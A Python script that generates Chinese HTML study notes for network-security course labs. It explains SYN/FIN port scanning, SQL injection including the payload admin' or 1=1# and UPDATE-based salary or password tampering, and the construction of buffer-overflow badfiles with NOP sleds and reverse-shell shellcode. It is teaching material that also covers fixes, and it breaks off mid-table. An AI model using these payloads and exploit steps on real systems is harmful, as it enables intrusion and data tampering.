from pathlib import Path
from html import escape

ROOT = Path(r'D:\forcollege\wlgfjs')
SOURCE_REPO = ROOT / 'network-attack-and-defense'
DEEP = {}


def snippet(relpath, a, b):
    lines = (SOURCE_REPO / relpath).read_text(encoding='utf-8').splitlines()
    rows = []
    for n in range(a, b + 1):
        rows.append(f'<span class="sn">{n:>4}</span>{escape(lines[n - 1])}')
    return (
        f'<div class="sr-snippet" role="group" aria-label="源代码 {escape(relpath)} 第 {a}–{b} 行">'
        f'<pre><code>{chr(10).join(rows)}</code></pre></div>'
    )


def table(rows):
    trs = ''.join(
        f'<tr><td>{syntax}</td><td>{meaning}</td><td>{why}</td></tr>'
        for syntax, meaning, why in rows
    )
    return (
        '<div class="sr-table-wrap"><table class="sr-param-table">'
        '<thead><tr><th>语法 / 参数</th><th>含义</th><th>为什么是这个值 / 注意</th></tr></thead>'
        f'<tbody>{trs}</tbody></table></div>'
    )


def flags_table():
    return (
        '<div class="sr-table-wrap"><table class="sr-param-table sr-flags-table">'
        '<thead><tr><th>TCP 标志</th><th>十六进制位</th><th>Scapy 字符串</th><th>记住它</th></tr></thead>'
        '<tbody>'
        '<tr><td>FIN</td><td><code>0x01</code></td><td><code>"F"</code></td><td>结束连接（或 FIN 扫描的探测位）</td></tr>'
        '<tr><td>SYN</td><td><code>0x02</code></td><td><code>"S"</code></td><td>同步/建立连接；SYN 扫描只置它</td></tr>'
        '<tr><td>RST</td><td><code>0x04</code></td><td><code>"R"</code></td><td>重置连接；关闭端口的响应</td></tr>'
        '<tr><td>PSH</td><td><code>0x08</code></td><td><code>"P"</code></td><td>尽快把数据交给上层</td></tr>'
        '<tr><td>ACK</td><td><code>0x10</code></td><td><code>"A"</code></td><td>确认号有效</td></tr>'
        '<tr><td>URG</td><td><code>0x20</code></td><td><code>"U"</code></td><td>紧急指针有效</td></tr>'
        '</tbody></table></div>'
        '<p class="deep-small">所以 <code>flags="S"</code> = 仅有 SYN；<code>flags="F"</code> = 仅有 FIN；'
        '<code>flags="R"</code> = 仅有 RST；<code>flags="PA"</code> = PSH+ACK。'
        'Scapy 会把几个字符串合成一个位掩码：<code>SA</code> = 0x12，<code>RA</code> = 0x14。</p>'
    )


DEEP['lab02'] = f'''
<div class="deep-section">
  <h3 class="deep-title">逐行语法 / 参数拆解</h3>
  <p class="deep-intro">把这里的函数调用、变量和常量拆开看：谁在发，发什么，每个参数控制哪一位，为什么取那个值。先记住 TCP 标志位；后面看到 <code>flags=</code> 就能直接换算。</p>
  {flags_table()}

  <h4 class="deep-h">01-S.py · <code>build_syn_packet()</code>（L133–147）</h4>
  {snippet('lab02-port-scanning/code/01-S.py', 133, 147)}
  <p class="deep-lead">这个函数只负责“造一个 SYN 探测包”，还不负责发送。Scapy 的对象可以像搭积木一样用 <code>/</code> 叠起来。</p>
  {table([
    ('<code>def build_syn_packet(dst_ip: str, dst_port: int, src_port: int):</code>', '函数签名：三个参数依次是目标 IP、目标端口、源端口。<code>: str</code>/<code>: int</code> 只是类型标注，不强制检查。', '由 <code>syn_scan()</code> 传入：<code>dst_ip</code> 来自 DST_IP，<code>dst_port</code> 来自 DST_PORT，<code>src_port</code> 来自第 216 行的随机数。'),
    ('<code>IP(dst=dst_ip)</code>', '构造一个 IPv4 层。<code>dst=</code> 是关键字参数，设置目的地址；未写源地址时，Scapy 发送时会按路由选本机出接口地址。', '默认 <code>DST_IP = "127.0.0.1"</code>（第 38 行）；本实验只扫本机回环。想扫别的授权目标才改它。'),
    ('<code>/</code>', 'Scapy 的<strong>层叠运算符</strong>，不是除法：左边 IP、右边 TCP，返回一个 IP/TCP 包。', '要让 TCP 段装在 IP 包里就必须这样叠层；仅写 TCP 不完整。'),
    ('<code>TCP(sport=src_port)</code>', '<code>sport</code> = 源端口，即扫描机这一侧的端口。', '<code>src_port</code> 由第 216 行 <code>RandShort()</code> 随机给出。随机是为了像很多不同的探测连接，避免每次复用同一四元组；对单次探测而言，具体端口不是判断依据。'),
    ('<code>dport=dst_port</code>', '<code>dport</code> = 目的端口，也就是要探测的目标端口。', '函数参数，默认由 <code>DST_PORT = 8000</code>（第 39 行）传入；8000 是实验里临时 <code>http.server</code> 的端口，停止服务后可再扫 8000 做“同端口关/开”对照。'),
    ('<code>flags="S"</code>', 'TCP <code>flags</code> 字段；字符串 <code>"S"</code> 只置 SYN 位（0x02）。', 'SYN 扫描的握手第一步只应发 SYN，等待目标回 SYN+ACK（开放）或 RST+ACK（关闭）。不能写 <code>"A"</code>、<code>"SA"</code> 或留空。'),
    ('<code>seq=1000</code>', 'TCP 序列号（32 位），标记本段字节流起点。', '实验的 SYN 探测不需要猜中谁的初始序列号，也不继续第三次握手；用一个固定整数即可。它不是协议规定“必须是 1000”，任何 0–0xffffffff 都可以；真实客户端会随机生成 ISN。'),
    ('<code>window=1024</code>', 'TCP 接收窗口大小（16 位字段），表示本端愿意接收多少字节。', '代码只探测端口，不接收应用数据；这里填一个普通值让包头看起来正常。不是服务端判断开放的依据。'),
    ('<code>options=[("MSS", 1460)]</code>', 'TCP 选项列表；每个选项是一个 <code>(名字, 值)</code> 元组。MSS = Maximum Segment Size（最大段大小），1460 表示约 1500 MTU − 20 IP 头 − 20 TCP 头。', '为了让 SYN 更像正常主机/Nmap 的 SYN 报文；判断端口只需 responses 的 flags，这个选项被删掉也不影响逻辑。'),
    ('<code>return IP(...) / TCP(...)</code>', '返回构造好的包对象，类型是 Scapy 的 IP/TCP 包。<code>return</code> 把结果交给调用者。', '第 218 行 <code>syn_pkt = build_syn_packet(...)</code> 保存它，后面由 <code>sr1()</code> 或 <code>send()</code> 发送。'),
  ])}
  <p class="deep-note"><strong>源码里这些值的来历：</strong>第 38–40 行 <code>DST_IP="127.0.0.1"</code>、<code>DST_PORT=8000</code>、<code>TIMEOUT=3</code> 是默认测试参数；第 216 行 <code>src_port = int(RandShort())</code> 产生随机源端口。第 133–147 行这个函数不判断端口状态，它只是构造包。</p>

  <h4 class="deep-h">01-S.py · <code>is_syn_ack()</code> / <code>is_rst_ack()</code>（L244–251）</h4>
  {snippet('lab02-port-scanning/code/01-S.py', 244, 251)}
  {table([
    ('<code>flags == 0x12</code>', '把响应的 TCP flags 位掩码与 0x12 比。0x12 = 0x10(ACK) + 0x02(SYN)。', '说明响应恰好是 SYN+ACK：目标在“同意建立连接”的第二步。'),
    ('<code>str(flags) == "SA"</code>', 'Scapy 的 FlagValue 转字符串会显示为标志名缩写，SA 就是 SYN+ACK。', '用两种写法是为了适配 Scapy 版本的表示；逻辑上等价于检查 0x12。'),
    ('<code>flags == 0x14</code>', '0x14 = 0x10(ACK) + 0x04(RST)。', 'RST+ACK 是关闭端口的典型响应；不是“主机没存活”。'),
    ('<code>str(flags) == "RA"</code>', '同一响应的文字标志名；R = RST，A = ACK。', '与 0x14 等价，冗余但方便读。'),
    ('<code>-> bool</code>', '函数返回布尔值：True 表示满足这个标志组合。', '给后面的 <code>if is_syn_ack(flags):</code> 当条件用。'),
  ])}
  <p class="deep-note">为什么用十六进制？方便看“位”：<code>0x10 | 0x02 = 0x12</code>。如果同时收到 SYN+RST（不常见）就不等于 0x12，也不会被误判。完整位表见本组最上方的 TCP flags 表。</p>

  <h4 class="deep-h">01-S.py · <code>judge_result()</code>（L254–281）</h4>
  {snippet('lab02-port-scanning/code/01-S.py', 254, 281)}
  {table([
    ('<code>if resp is None:</code>', '<code>resp</code> 是收到并解析出的包；<code>None</code> 表示 <code>sr1()</code> 在 timeout 内没收到响应。', '没收到响应既可能是真实无响应，也可能是被防火墙丢弃或探测包没送到，所以不能判 Open。代码返回 <code>Open|Filtered</code>。'),
    ('<code>return "Open|Filtered"</code>', '字符串结果。<code>|</code> 是结果名的一部分，表示“开放或被过滤，无法区分”。', 'FIN/Null/Xmas 的常规结论；但注意：对于 SYN 扫描，你的 Q1 表写无响应 = <code>Filtered</code>，考试按 Q1。此处代码是演示脚本的简化。'),
    ('<code>if not resp.haslayer(TCP):</code>', '<code>haslayer(TCP)</code> 查整包有没有 TCP 层；<code>not</code> 取反。', '如果回来的是 ICMP 之类的非 TCP 包，不能按 TCP flags 判断，代码就返回 <code>Filtered</code>。'),
    ('<code>flags = resp.getlayer(TCP).flags</code>', '<code>getlayer(TCP)</code> 取 TCP 层对象，再读它的 <code>flags</code> 字段。', '拿到实际响应标志，交给后面的两个 <code>is_...</code> 函数比较。'),
    ('<code>if is_syn_ack(flags):</code>', '条件：响应是 SYN+ACK。', '意味着目标在该端口上处于监听/允许连接状态，所以端口开放。'),
    ('<code>IP(dst=dst_ip) / TCP(sport=src_port, dport=dst_port, flags="R")</code>', '构造一个 RST 包：目的 IP 原目标，源端口仍用刚才探测的 sport，目的端口仍是 dport，flags 只置 RST。', '四元组要和刚才 SYN 的源端口/目的 IP/目的端口一致，目标才会把这个 RST 视为同一次握手；发 RST 是为了中止握手、不完成第三次 ACK。'),
    ('<code>send(rst_pkt, verbose=0)</code>', '<code>send()</code> 发三层包；<code>verbose=0</code> 关闭 Scapy 的逐包输出。', '收到 SYN+ACK 后立即发，不等应用数据；这就是“半开”。'),
    ('<code>if is_rst_ack(flags):</code> → <code>return "Closed"</code>', '条件：响应是 RST+ACK。', '目标明确拒绝该端口，所以端口关闭。'),
    ('<code>return f"Unexpected({flags})"</code>', 'f-string 把 flags 的值嵌进返回字符串；这是兜底分支。', '收到既非 SYN+ACK 也非 RST+ACK 的异常响应时，不硬判，报告 Unexpected。'),
  ])}
  <p class="deep-note"><strong>“半开”在哪里发生？</strong>在 <code>is_syn_ack(flags)</code> 的分支里：只要看到 SYN+ACK，脚本就 <code>send(rst_pkt)</code> 并返回 Open，不会发第三次握手的 ACK。因此服务端没有完成连接，应用层没有 <code>accept()</code> 到数据。需要 raw socket 是因为要自定义 flag 字段并伪造 RST。</p>

  <h4 class="deep-h">01-S.py · 收发调用 <code>sr1()</code>（L150–163，常用片段）</h4>
  {snippet('lab02-port-scanning/code/01-S.py', 150, 163)}
  <p class="deep-lead"><code>sr1(pkt, timeout=..., verbose=0)</code> 的 <code>sr</code> = send &amp; receive，<code>1</code> = 只取第一个响应。它发送三层包并返回一个解析后的响应包；超时返回 <code>None</code>。</p>
  {table([
    ('<code>syn_pkt</code>', '要发送的包对象（第 218 行构造的 IP/TCP 包）。', '调用 <code>sr1()</code> 才会真正发出；之前只是纯构造。'),
    ('<code>timeout=timeout</code>', '等待时间（秒）。这里的函数参数默认 3；调用时传 <code>TIMEOUT</code>（第 40 行）。', '3 秒是实验默认值；超时须大于网络往返时间。太短会把正常延迟误判为无响应。'),
    ('<code>verbose=0</code>', 'Scapy 是否打印额外收发信息；0 表示安静。', '脚本自己打印结果，不希望 Scapy 命令行输出干扰；不改变网络行为。'),
    ('<code>return sr1(...)</code>', '返回响应的包对象或 None。', '交给 <code>judge_result()</code> 的 <code>resp</code>；后面用 <code>haslayer()</code>/<code>getlayer()</code> 取 TCP 层。'),
  ])}

  <h4 class="deep-h">02-F.py · <code>build_fin_packet()</code>（L111–119）</h4>
  {snippet('lab02-port-scanning/code/02-F.py', 111, 119)}
  {table([
    ('<code>flags = "F"</code>', '把局部变量 <code>flags</code> 设为字符串 "F"，即 FIN 位（0x01）。下一行 <code>TCP(..., flags=flags)</code> 使用它。', 'FIN 扫描要发送的探测位置；若写 <code>"S"</code> 就变成 SYN 扫描，若写 <code>""</code> 是 NULL 扫描，<code>"FPU"</code> 是 Xmas 扫描。'),
    ('<code>IP(dst=dst_ip)</code>', 'IPv4 层，目的地址来自参数 <code>dst_ip</code>（默认 127.0.0.1）。', '与 SYN 扫描相同，目标由 DST_IP 决定。'),
    ('<code>TCP(sport=src_port, dport=dst_port, flags=flags)</code>', '源端口、目的端口、标志位分别为参数 sport/dport 和刚设的 flags。FIN 扫描不设置 seq/window/MSS。', '<code>src_port</code> 是第 174 行随机生成的临时端口；<code>dport</code> 是探测的目标端口。不设 seq 时用 Scapy 默认 0；对 FIN 探测而言只取决于 flags，不靠 seq 猜。'),
  ])}

  <h4 class="deep-h">02-F.py · <code>is_rst_ack()</code>（L197–205）</h4>
  {snippet('lab02-port-scanning/code/02-F.py', 197, 205)}
  {table([
    ('<code>int(flags)</code>', '把 Scapy 的 FlagValue 转成整数位掩码；比如 RST+ACK 会变成 0x14。', '先转 int 才能做按位运算。'),
    ('<code>&amp; 0x04</code>', '<code>&amp;</code> 是按位与：只检查第 2 位（RST）有没有置位。0x04 的二进制是 0000 0100。', 'R（0x04）和 RST+ACK（0x14）都含这个位，所以这一写法比只匹配 <code>"RA"</code> 更全面。Windows 可能只回 RST（没有 ACK）。'),
    ('<code>bool(...)</code>', '非 0 结果转 True，0 转 False；函数的 bool 返回值。', '<code>if is_rst_ack(flags):</code> 的条件判断。'),
    ('<code>return bool(int(flags) &amp; 0x04)</code>', '整体含义：响应的 flags 只要含 RST 位就返回 True。', '为什么不用 == 0x14？Windows 有的响应只有 RST；只要 RST 就足以说明“关闭”。'),
  ])}

  <h4 class="deep-h">02-F.py · <code>judge_result()</code>（L208–227）</h4>
  {snippet('lab02-port-scanning/code/02-F.py', 208, 227)}
  {table([
    ('<code>if resp is None:</code>', '没收到响应（sr1 超时）。', '按 RFC，开放的 Linux 端口收到 FIN 不回复，但防火墙也可能静默丢包，因此只能是 <code>Open|Filtered</code>，不能下结论 Open。'),
    ('<code>return "Open|Filtered"</code>', '字符串结果，含义是“开放或被过滤，二者无法区分”。', '这里用竖线是结果名称的一部分；不要解释成“开放并过滤”。'),
    ('<code>if not resp.haslayer(TCP):</code>', '没有 TCP 层（例如 ICMP 响应）。', '无法用 TCP flags 判断，返回 <code>"Filtered"</code>。'),
    ('<code>flags = resp.getlayer(TCP).flags</code>', '取响应 TCP 层的 flags 字段。', '给 <code>is_rst_ack(flags)</code> 检查 RST 位。'),
    ('<code>if is_rst_ack(flags):</code> → <code>return "Closed"</code>', '响应中含有 RST 位（通常 RST+ACK）。', '收到 RST 说明目标对 FIN 探测拒绝或关闭端口。'),
    ('<code>return f"Unexpected({flags})"</code>', '其他响应（比如 SYN+ACK）不按 FIN 预期，返回可打印的 Unexpected。', '防止把非预期响应误当成 Closed/Open。'),
  ])}
  <p class="deep-note"><strong>为什么 FIN 不能报告为 Open：</strong>无响应 = 开放或被过滤，两者在报文层面无法区分。Linux 的开放端口按 RFC 忽略 FIN；Windows 的协议栈却会对开放端口也回 RST（所以同样脚本在 Windows 被判 Closed）。这不是 <code>02-F.py</code> 算错，而是目标协议栈不同。实验里的结论按目标系统记录：Linux 开放 → 无响应 → Open|Filtered，Linux 关闭 → RST → Closed；Windows 两者都可能回 RST → 判 Closed。</p>
</div>
'''


DEEP['lab04'] = f'''
<div class="deep-section">
  <h3 class="deep-title">逐行语法 / 参数拆解</h3>
  <p class="deep-intro">PHP 读代码先认五种符号：<code>$x</code> 是变量；<code>$_GET['x']</code> 取 URL 查询参数；<code>$obj-&gt;method()</code> 调对象方法；双引号字符串会展开变量（漏洞来源）；<code>?</code> 是 Prepared Statement 的占位符（修复关键）。</p>

  <h4 class="deep-h">修复版 <code>defense/unsafe.php</code> · 第 28–30 行：取输入并哈希</h4>
  {snippet('lab04-sql-injection/code/Labsetup/image_www/Code/defense/unsafe.php', 28, 30)}
  {table([
    ('<code>$_GET[\'username\']</code>', '超全局数组 <code>$_GET</code> 保存 URL 查询字符串的参数；<code>[\'username\']</code> 取键为 username 的值，也就是登录 HTTP 请求里的用户名。', '本实验登录表单用 GET 提交，所以从 <code>$_GET</code> 取。若表单是 POST，就应该从 <code>$_POST</code> 取。值来自请求，永远不可信。'),
    ('<code>$input_uname = ...</code>', '把取到的用户名赋给变量 <code>$input_uname</code>，供后面绑定参数使用。', '变量名只是记号：<code>input_uname</code> = input username。'),
    ('<code>$_GET[\'Password\']</code>', '取 HTTP 请求传来的原始口令，键名大小写是数据库/代码约定。', '<code>Password</code> 首字母大写是原实验表单字段名。'),
    ('<code>sha1($input_pwd)</code>', '<code>sha1()</code> 计算 SHA-1 哈希，返回 40 位十六进制字符串。', '实验数据库里的 Password 列保存的是 SHA-1(密码) 而不是明文，所以查询前要先把输入转换成同样的哈希。SHA-1 是哈希不是加密，也不应该当现代密码存储方案。'),
    ('<code>$hashed_pwd = ...</code>', '把哈希后的口令存入变量，随后作为 Prepared Statement 的第二个参数。', '与后面的 <code>WHERE Password = ?</code> 对应；不能把 <code>$input_pwd</code> 直接传进去。'),
  ])}

  <h4 class="deep-h">修复版 <code>defense/unsafe.php</code> · 第 36–46 行：Prepared Statement 全流程</h4>
  {snippet('lab04-sql-injection/code/Labsetup/image_www/Code/defense/unsafe.php', 36, 46)}
  {table([
    ('<code>$stmt = $conn-&gt;prepare( ... )</code>', '<code>$conn</code> 是第 33 行 <code>getDB()</code> 得到的 mysqli 连接对象；<code>-&gt;</code> 是 PHP 对象成员运算符；<code>prepare()</code> 把 SQL 模板提交给 MySQL 解析并返回语句对象 <code>$stmt</code>。', '调用 <code>prepare()</code> 而不是 <code>query()</code>，是修复 SQLi 的起点。模板在数据进来前就固定了语法结构。'),
    ('<code>SELECT id, name, eid, salary, ssn</code>', '要 SELECT 的 5 个列名，顺序与后面 <code>bind_result()</code> 的 5 个变量一一对应。', '列固定；不要用 <code>SELECT *</code>，否则列顺序和数量变化时 <code>bind_result</code> 容易错。'),
    ('<code>FROM credential</code>', '从 <code>credential</code> 表取行。', '这是实验数据库中的员工/账户表。'),
    ('<code>WHERE name = ? AND Password = ?</code>', '过滤条件里 <code>?</code> 是占位符。两个 <code>?</code> 按从左到右顺序，分别接收第 42 行 <code>bind_param()</code> 的两个变量。', '占位符不要加单引号！<code>?</code> 本身是语法的一部分。写 <code>name = \'?\'</code> 就变成字符串字面量，不是绑定。'),
    ('<code>$stmt-&gt;bind_param("ss", $input_uname, $hashed_pwd)</code>', '<code>bind_param(类型, 值1, 值2, ...)</code>：<code>"ss"</code> 是类型串，两个 <code>s</code> 对应两个 <code>?</code>，表示它们都按 string 处理；后面的两个变量按顺序绑定。', '<code>s</code>=string；如果参数是整数用 <code>i</code>，浮点用 <code>d</code>，二进制大对象用 <code>b</code>。若有两个参数而类型串只有 <code>"s"</code> 会不匹配。'),
    ('<code>$stmt-&gt;bind_param("ss", ...)</code> 的 <code>$hashed_pwd</code>', '绑定第二个参数时传入的是之前 SHA-1 过的口令。', '它对应 <code>Password = ?</code>；如果把明文 <code>$input_pwd</code> 绑定进去，永远查不到已有哈希，正常登录也会失败。'),
    ('<code>$stmt-&gt;execute()</code>', '执行已经 prepare 的语句，此时 MySQL 才拿到绑定的值并运行查询。', '数据与 SQL 语法结构分离：即使值里有 <code>\'</code>、<code>OR 1=1</code>、<code>#</code>，MySQL 也把它们只当普通字符串。'),
    ('<code>$stmt-&gt;bind_result($id, $name, $eid, $salary, $ssn)</code>', '把 SELECT 出来的列按顺序绑定到本地变量。', '列顺序必须和 SELECT 一致（id, name, eid, salary, ssn）。'),
    ('<code>$stmt-&gt;fetch()</code>', '从结果集中取下一行并填入 <code>bind_result</code> 的变量；返回布尔值表示有没有取到。', '登录查询最多匹配一行账户；取到行后，页面后面的 PHP/HTML 才显示这些字段。'),
    ('<code>$stmt-&gt;close()</code>', '关闭语句对象，释放服务器端语句资源。', '与连接关闭 <code>$conn-&gt;close()</code>（第 49 行）不是同一件事。'),
  ])}
  <p class="deep-note"><strong>为什么这样就修好了？</strong><code>prepare()</code> 先固定 “SELECT ... WHERE name = ? AND Password = ?” 的 SQL 结构；<code>bind_param()</code> 随后只填两个位置，输入不会改变关键字、引号、注释符、OR 逻辑。原来的登录绕过 payload 到了这里只会被当作一个很长的用户名/口令字符串，匹配不到正常记录。</p>

  <h4 class="deep-h">对照漏洞版 <code>unsafe_home.php</code> · 第 73–76 行</h4>
  {snippet('lab04-sql-injection/code/Labsetup/image_www/Code/unsafe_home.php', 73, 76)}
  {table([
    ('双引号里的 <code>$input_uname</code>', 'PHP 在双引号字符串中会解析以 <code>$</code> 开头的变量：这里直接把用户名和哈希口令拼进 SQL 文本。', '这是“把数据当代码”的入口。用户名本来是值，但拼接后能闭合单引号、写 <code>OR 1=1</code> 或 <code>#</code>，改变 SQL 语法。'),
    ('<code>WHERE name= \'$input_uname\' and Password=\'$hashed_pwd\'</code>', '原 SQL 有两个过滤条件，用户名/口令各被单引号包住。', 'payload <code>admin\' or 1=1#</code> 把单引号闭合，令 <code>OR 1=1</code> 恒真，<code>#</code> 注释掉原有口令条件。'),
    ('<code>$conn-&gt;query($sql)</code>', '<code>query()</code> 执行一条现成的 SQL 字符串并返回结果集（或布尔）。', '没有先 prepare；SQL 文本已带着用户输入。对比修复版的 prepare/bind/execute，就能看到差别。'),
  ])}
  <p class="deep-note"><strong>把 payload 代进去：</strong>用户名输入 <code>admin\' or 1=1#</code> 后，WHERE 的字符串被闭合，后面变成 <code>OR 1=1</code>；在 MySQL 中 <code>#</code> 直至行尾是注释，原本的 <code>and Password=...</code> 被忽略，条件恒真。</p>

  <h4 class="deep-h">漏洞版 <code>unsafe_edit_backend.php</code> · 第 51–56 行：UPDATE 注入</h4>
  {snippet('lab04-sql-injection/code/Labsetup/image_www/Code/unsafe_edit_backend.php', 51, 56)}
  {table([
    ('<code>UPDATE credential SET ...</code>', '要更新的表是 <code>credential</code>；<code>SET</code> 后面列出一串 <code>列名=\'值\'</code> 的赋值。', '比 SELECT 注入危害更大的地方：可篡改数据库内容。'),
    ('<code>nickname=\'$input_nickname\'</code> 等', '来自第 21–25 行 <code>$_GET</code> 的用户输入被直接放进单引号内部。', '攻击者在 Nickname 等可写字段中提交带单引号的字符串，闭合当前值后追加新的 SET 子句，例如修改工资或密码。'),
    ('<code>where ID=$id;</code>', 'WHERE 按主键 <code>ID</code> 限制到当前登录用户；<code>$id</code> 来自 session，不是 attacker 提供的 URL 参数。', '因为 WHERE 在末尾被固定，payload 往往用 <code>#</code> 注释掉它，或在追加的 SET/WHERE 中控制范围。'),
    ('<code>$conn-&gt;query($sql)</code>（第 56 行）', '直接执行拼接好的 UPDATE 字符串。', '<code>query()</code> 同样可用于 UPDATE；它返回布尔值表示成功/失败。不像 SELECT 有结果集。'),
    ('<code>header("Location: unsafe_home.php"); exit();</code>（第 58–59 行）', '执行后重定向回首页并终止当前脚本。', '不是安全控制，只是页面流程；漏洞已经发生了。'),
  ])}
  <p class="deep-note"><strong>UPDATE 注入答题结构：</strong>source 是用户可写的 Nickname/Email/Address 等字段；sink 是第 51/54 行把变量插进 SQL；利用方式是闭合引号、追加 SET，例如把 <code>salary</code> 改大、把别人密码改成已知 SHA1；<code>#</code> 注释余下条件。修复同样要 Prepared Statement。</p>
</div>
'''


DEEP['lab07'] = f'''
<div class="deep-section">
  <h3 class="deep-title">逐行语法 / 参数拆解</h3>
  <p class="deep-intro">这两个 Python 脚本在造 517 字节的 <code>badfile</code>。要读懂它们，先理解 Python 的 <code>bytearray</code>、切片赋值、<code>to_bytes</code>，再回到“栈上哪一段放 Shellcode、哪 4 个字节是返回地址”。</p>

  <h4 class="deep-h">共同语法：<code>bytearray</code>、<code>0x90</code> 与切片</h4>
  {snippet('lab07-buffer-overflow/code/exploit_L1.py', 16, 21)}
  {table([
    ('<code>bytearray(0x90 for i in range(517))</code>', '<code>bytearray()</code> 创建一个<strong>可变</strong>的字节数组；括号里是生成器表达式：<code>for i in range(517)</code> 循环 517 次，每次都产生一个 <code>0x90</code>。所以结果长度 517，每个元素都是 0x90（十进制 144）。', '0x90 是 x86 的 NOP（no operation）机器码；执行它会“滑”到下一字节。517 不是 magic：lab 的服务端 <code>fread</code> 会读取 517 字节，所以 payload 也写满 517 字节。'),
    ('<code>range(517)</code>', '从 0 到 516（不含 517）的整数序列。Python 的 <code>range(stop)</code> 结束值不包含。', '只用来生成 517 个 NOP，不用逐个手写。'),
    ('<code>start = 517 - len(shellcode)</code>', '<code>len()</code> 取长度；<code>len(shellcode)</code> = 136，所以 <code>start</code> = 381。这是把 shellcode 放在最后的起始下标。', '前面 0–380 全是 NOP 雪橇；381–516 是 Shellcode。后面 ret 指向雪橇内，CPU 就会一路滑到 Shellcode。'),
    ('<code>content[start:start + len(shellcode)] = shellcode</code>', 'Python 切片：下标从 0 开始；<code>[start:end]</code> 包含 start、不包含 end。这里把末尾 136 字节替换成 <code>shellcode</code>（bytes）。', 'Python 切片赋值允许用等长 bytes 覆盖 <code>bytearray</code>；<code>bytearray</code> 可变，所以能修改。'),
    ('<code>.encode("latin-1")</code>（第 14 行）', '<code>str.encode(编码)</code> 把字符串转成 bytes；<code>latin-1</code> 把码位 0x00–0xFF 一一映射成单字节。', 'Shellcode 字符串里有 <code>\\xeb</code> 这类高位字节；如果用 UTF-8，0x80 以上会被编码成 2 字节而变样。latin-1 保持原字节。'),
  ])}
  <p class="deep-note"><strong>Shellcode 这一大段是什么？</strong>第 3–14 行的 <code>"\\xeb\\x29..."</code> 是预先生成的机器码，最后几行 <code>"/bin/bash*"</code> 等是给 <code>execve</code> 的参数。读代码时不用逐个背 opcode：只要知道它在栈上执行时会调用 <code>execve("/bin/bash", ["-c", "....反向 shell...."])</code>，最终拿到交互式 shell。</p>

  <h4 class="deep-h">exploit_L1.py · 第 24–39 行：地址、offset、写 badfile</h4>
  {snippet('lab07-buffer-overflow/code/exploit_L1.py', 24, 39)}
  {table([
    ('<code>bufaddr = 0xffffd5c8</code>', '<code>0x</code> 前缀是十六进制整数（Python 的 int）；<code>0xffffd5c8</code> 是 lab 服务器打印的本轮 Buffer 起始地址。', '不是通用常量：容器重启/环境变化会变。实验时要读服务器输出重新填。'),
    ('<code>ebpaddr = 0xffffd638</code>', '同一轮的 EBP（帧指针）地址；本示例与 bufaddr 相差 0x70 = 112 字节。', '同样必须用服务器输出，不是固定地址。'),
    ('<code>ret = 0</code>', '先给 <code>ret</code> 一个初值；后面循环找到候选地址才把它覆盖。', '防止没有候选地址时仍引用未定义变量（但紧接着 assert 会挡住含 0x00 的 ret）。'),
    ('<code>for k in range(125, 376):</code>', '<code>k</code> 依次取 125, 126, …, 375；<code>range</code> 不含上界 376，所以是 125–375，共 251 个候选偏移。', '这些偏移落在 NOP 雪橇的安全范围（NOP 是 0–380）。起点/终点是解法选的安全区间，不是协议规定；选 125 起步可以避开低地址的地址字节限制。'),
    ('<code>(bufaddr + k).to_bytes(4, "little")</code>', '<code>bufaddr + k</code> 是候选返回地址；<code>int.to_bytes(4, "little")</code> 把它变成 4 字节，最低有效字节放最前（x86 是 little-endian）。', 'NOP 雪橇内任何 k 都可以；但要保证这 4 字节可作为 C 字符串内容。'),
    ('<code>if b"\\x00" not in (...):</code>', '检查这 4 字节中是否含 0x00。<code>b"\\x00"</code> 表示一个字节 0x00；<code>not in</code> 表示不包含。', '漏洞程序会用 <code>strcpy()</code> 复制 badfile：遇到第一个 0x00 就停止。若地址含空字节，只能复制一半，EIP 就被覆盖成错的。'),
    ('<code>ret = bufaddr + k; break</code>', '找到第一个不含 0x00 的候选地址，赋给 ret，并立即退出 for 循环。', '只需要一个能用地址；不必找所有候选。'),
    ('<code>offset = (ebpaddr - bufaddr) + 4</code>', '先算 EBP 到 BUF 的距离，再加 4 字节：saved EBP 本身占 4 字节，返回地址槽紧跟在它后面。若在本例，112+4=116。', '这是“返回地址在 content 的哪个下标”。忘记 +4 就会覆盖 saved EBP 而不是 EIP。'),
    ('<code>assert b"\\x00" not in (ret).to_bytes(4, "little")</code>', '<code>assert 条件, "消息"</code>：条件为假时抛 AssertionError。<code>(ret).to_bytes(4, "little")</code> 再检查一次，确保 ret 不带 0x00。', '把检查写成硬要求，出错时立刻能看到原因；消息会打印。'),
    ('<code>content[offset:offset+4] = (ret).to_bytes(4, "little")</code>', '把 4 个字节写入 <code>bytearray</code> 的 offset 到 offset+3。', '小端字节序写 EIP 槽：低字节在前，CPU 读取时才能还原成 ret 的 32 位地址。'),
    ('<code>with open("badfile", "wb") as f: f.write(content)</code>', '<code>open()</code> 打开文件；<code>"wb"</code> = 写入二进制（write binary）。<code>with ... as f</code> 自动关闭文件。', '目标漏洞程序只从 <code>badfile</code> 读 payload；写文件名必须一致。用 <code>"wb"</code> 才能写入任意字节，文本模式会把 0x0a 等做换行转换/编码。'),
  ])}
  <p class="deep-note"><strong>完整流程：</strong>先读服务器输出的 B、E → 算 offset=(E−B)+4 → 在 NOP 雪橇里挑一个不含 0x00 的 <code>ret=B+k</code> → 把这个 32 位小端地址写到 payload 的 offset → 写入 badfile → 漏洞程序把 payload 读进栈后返回，EIP 就跳进雪橇并最终执行 Shellcode。</p>

  <h4 class="deep-h">exploit_L2.py · 第 21–29 行：不知道 BUF_SIZE 时的“喷洒”</h4>
  {snippet('lab07-buffer-overflow/code/exploit_L2.py', 16, 29)}
  {table([
    ('<code>bufaddr = 0xffffd098</code>', '服务器只给 Buffer 地址；L2 不打印 EBP，BUF_SIZE 只知道在 100–200 之间。', '地址必须是本次运行服务器给出的地址，不能拿 L1 的地址用。'),
    ('<code>ret = bufaddr + 300</code>', '候选 EIP 值 = 缓冲区起始 + 300。偏移 300 位于纯 NOP 区：喷洒区在 [100,216)，雪橇 0–380，Shellcode 381–516。', '为什么不是 bufaddr+100？100–215 是下面要写满的“返回地址字节喷洒区”，指向那里会把地址字节当指令执行。指向 300 则仍在 NOP 雪橇内。'),
    ('<code>for offset in range(100, 216, 4):</code>', '<code>start=100</code> → 100；<code>stop=216</code> 不含 216；<code>step=4</code> 每次加 4。即 100, 104, …, 212，共 29 次。', '32 位栈上的 EBP/返回地址是 4 字节对齐；BUF_SIZE∈[100,200] 时真实返回地址槽差 d=(E−B)+4 约在 [104,212]。把整个可能区间都写上 ret，无论真实 d 是哪一个，它都会被覆盖。'),
